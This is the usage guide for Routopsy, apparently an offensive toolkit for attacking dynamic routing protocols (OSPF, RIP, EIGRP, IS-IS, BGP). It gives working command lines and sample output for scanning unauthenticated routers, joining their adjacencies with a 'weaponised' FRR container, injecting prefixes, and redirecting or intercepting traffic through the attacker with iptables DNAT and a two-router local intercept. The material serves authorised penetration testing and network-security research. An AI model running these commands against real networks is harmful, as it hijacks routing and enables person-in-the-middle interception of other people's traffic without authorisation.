# DRP usage

Dynamic Routing Protocol attacks cover **OSPFv2, RIPv2, EIGRP, IS-IS and BGP**.
The workflow is the same for all of them:

1. [Scan](#scan) — find vulnerable speakers and build config templates.
2. [Attack](#attack) — deploy a weaponised router and establish an adjacency.
3. [Inject](#inject) — advertise networks to pull traffic toward you.
4. [Redirect](#redirect) — inject **and** terminate the traffic on your host.
5. [Local](#local) — manipulate only ingress traffic to your local subnet.

All commands run as root from `routopsy-toolkit/`. Remember `--clean` when done.

## Scan

The scan phase identifies vulnerable configurations and builds FRR config
templates (in `/tmp/config`, or `--path`) for use in the attack phase. It does
**not** build containers or attack.

```bash
# scan every protocol on eth0
sudo .venv/bin/python main.py --interface eth0 --scan

# scan only OSPF and IS-IS
sudo .venv/bin/python main.py --interface eth0 --protocol ospf isis --scan
```

`--count` sets how many packets to capture. For the multicast IGPs (OSPF/RIP/
EIGRP/IS-IS) a small count works because they chatter continuously. **BGP is
different** — a BGP OPEN only crosses the wire when a session (re)establishes,
so use `--scan-timeout` instead of a fixed count:

```bash
# bounded 20s capture — the right way to scan quiet unicast BGP
sudo .venv/bin/python main.py --interface eth0 --protocol bgp --scan --scan-timeout 20
```

Example detections:

```
[+]Detected a vulnerable OSPF configuration for 10.10.10.1
[+]Detected a vulnerable RIP configuration for 10.40.40.1
[+]Detected a vulnerable EIGRP configuration for 10.50.50.1
[+]Detected a vulnerable IS-IS configuration for 10.60.60.1 (system-id 1921.6800.0001, L2, area 49.0001)
[+]Detected an unauthenticated BGP speaker 10.20.20.1 (AS 65000, router-id 10.20.20.1)
```

![DRP scan](https://github.com/sensepost/routopsy/raw/master/docs/images/drp_scan.png)

A generated template (e.g. `/tmp/config/10.10.10.1_ospfd.conf`) contains exactly
what's needed to join the identified process — inspect or tweak it before
attacking.

## Attack

`--attack` implies `--scan`, then mounts the templates into an
[FRRouting](https://frrouting.org/) container (`routopsy-frr`) running on the
Docker **host network**, so routes it learns are installed into the host's own
routing table.

```bash
sudo .venv/bin/python main.py --interface eth0 --protocol ospf --attack --target 10.10.10.1
```

Inspect the weaponised router at any time:

```bash
sudo docker exec -it routopsy-frr vtysh -c "show ip route"
```

Learned routes also appear on the attacker host (`ip route`), because the
container uses host networking. From here you can enumerate and pivot into the
newly-learned networks. Run `--clean` when finished.

## Inject

`--inject` implies `--attack`. It advertises a network into the routing domain
by creating a static (blackhole) route, redistributing it into the protocol, and
using policy-based routing to forward matched traffic toward the host's default
gateway — a person-in-the-middle for that prefix.

```bash
# OSPF
sudo .venv/bin/python main.py --interface eth0 --protocol ospf --inject 10.99.0.0/16 --target 10.10.10.1
# BGP (pair with --scan-timeout so detection fires)
sudo .venv/bin/python main.py --interface eth0 --protocol bgp --inject 203.0.113.0/24 --target 10.20.20.1 --scan-timeout 20
# IS-IS
sudo .venv/bin/python main.py --interface eth0 --protocol isis --inject 10.88.88.0/24 --target 10.60.60.1
```

Confirm on the victim that the prefix was installed via the attacker, e.g.:

```
O>* 10.99.0.0/16 [110/0] via 10.10.10.254, eth1      # OSPF
I>* 10.88.88.0/24 [115/10] via 10.60.60.254, eth1    # IS-IS
*>i 203.0.113.0/24  10.20.20.254                     # BGP
```

### Protocol notes

- **BGP** peers must accept you. Routopsy defaults the weaponised router's ASN to
  the victim's observed ASN (the internal-BGP case: a compromised iBGP peer or
  route-reflector client), and sets `next-hop-self` so the injected prefix
  advertises correctly. For an eBGP target, pass `--asn <n>` with the ASN the
  victim expects from this peer — the weaponised router then runs `router bgp
  <n>` while still peering the victim's observed ASN. The victim must be willing
  to peer with you (an explicit neighbour, or a permissive `bgp listen range`).
- **IS-IS** rides 802.3/LLC and has no IP header; Routopsy fingerprints speakers
  from their L1/L2 LAN hellos and reads the target IP from the Interface-Address
  TLV. IS-IS SPF convergence after an adjacency can take ~30s before the injected
  route appears on the victim.

## Redirect

`--redirect` is `--inject` plus an `iptables` DNAT rule, so the matched traffic
terminates on your host instead of being forwarded to the real gateway — useful
for honeypots or for forwarding elsewhere with `socat`.

```bash
sudo .venv/bin/python main.py --interface eth0 --protocol ospf --redirect 1.3.3.0/24 --target 10.10.10.1
```

## Local

`--inject-local` and `--redirect-local` intercept traffic **destined to a host
on the attacker's own subnet**, coming *in* from the rest of the network. Use
them when you can't PitM a victim directly (e.g. ARP spoofing is mitigated) but
you can still influence routing so that *ingress* traffic to a neighbour of
yours is pulled through you first.

### The problem a plain inject can't solve

If you just injected `H/32` (the local host) into the routing domain, your
weaponised router would learn that route too and install it — pointing `H` at
itself — and then it would have **no way left to reach the real `H`** to forward
the traffic on. The flow would black-hole. The `-local` attack solves this with
**two** routers:

```
            rest of network                     attacker's local subnet
                  │                                      │
   [ victim/router R ]────────[ OUTER: routopsy-frr ]────┼────[ real host H ]
     routes H via the              (host networking)     │
     attacker (learns H/32)          │  docker0          │
                                     │                   │
                              [ INNER: routopsy-peer-frr ]
                               advertises H/32 into OSPF
```

1. The **inner** router (`routopsy-peer-frr`, on `docker0`) originates the
   attacked host's prefix (e.g. `H/32`) into the protocol via a static route.
2. The **outer** router (`routopsy-frr`, host-networked, peering the real victim)
   re-advertises that prefix into the real network, so the victim `R` now routes
   `H` **via the attacker**.
3. The outer carries a zebra route-map (`ip protocol ospf route-map rmap`) that
   **denies installing the attacked prefix in the attacker's own FIB**. So the
   attacker host keeps its original connected route to `H` and can still forward
   the intercepted traffic on to the real `H`.

The result is a transparent, one-way intercept: everything the wider network
sends to `H` now flows **through** the attacker, while `H` itself keeps working.

```bash
# Intercept ingress traffic to a local host H (10.80.80.50), via victim router R
sudo .venv/bin/python main.py --interface eth0 --protocol ospf \
     --inject-local 10.80.80.50/32 --target 10.80.80.1
```

Verify: on the victim `R`, `H`'s route now points at the attacker —
`O>* 10.80.80.50/32 via <attacker>` — yet `H` is still reachable, and a capture
on the attacker shows the inbound traffic to `H` transiting it.

### redirect-local

`--redirect-local` is the same, plus an `iptables` DNAT rule that rewrites the
intercepted traffic's destination to the attacker itself — so instead of being
forwarded on to the real `H`, it **terminates on the attacker** (honeypot, or
forward elsewhere with `socat`).

```bash
sudo .venv/bin/python main.py --interface eth0 --protocol ospf \
     --redirect-local 10.80.80.50/32 --target 10.80.80.1
```

> Both `-local` attacks rely on the attacker host forwarding traffic, which
> Routopsy enables (`net.ipv4.ip_forward=1`) for the duration and restores on
> `--clean`. Convergence is slower than a normal inject: the attack builds a
> second OSPF adjacency over `docker0`, so on a broadcast segment allow ~1–2
> minutes for the DR election and LSAs before the route appears on the victim.

---

Practise all of this safely in the [Playground](Playground). When finished:

```bash
sudo .venv/bin/python main.py --interface eth0 --clean
```
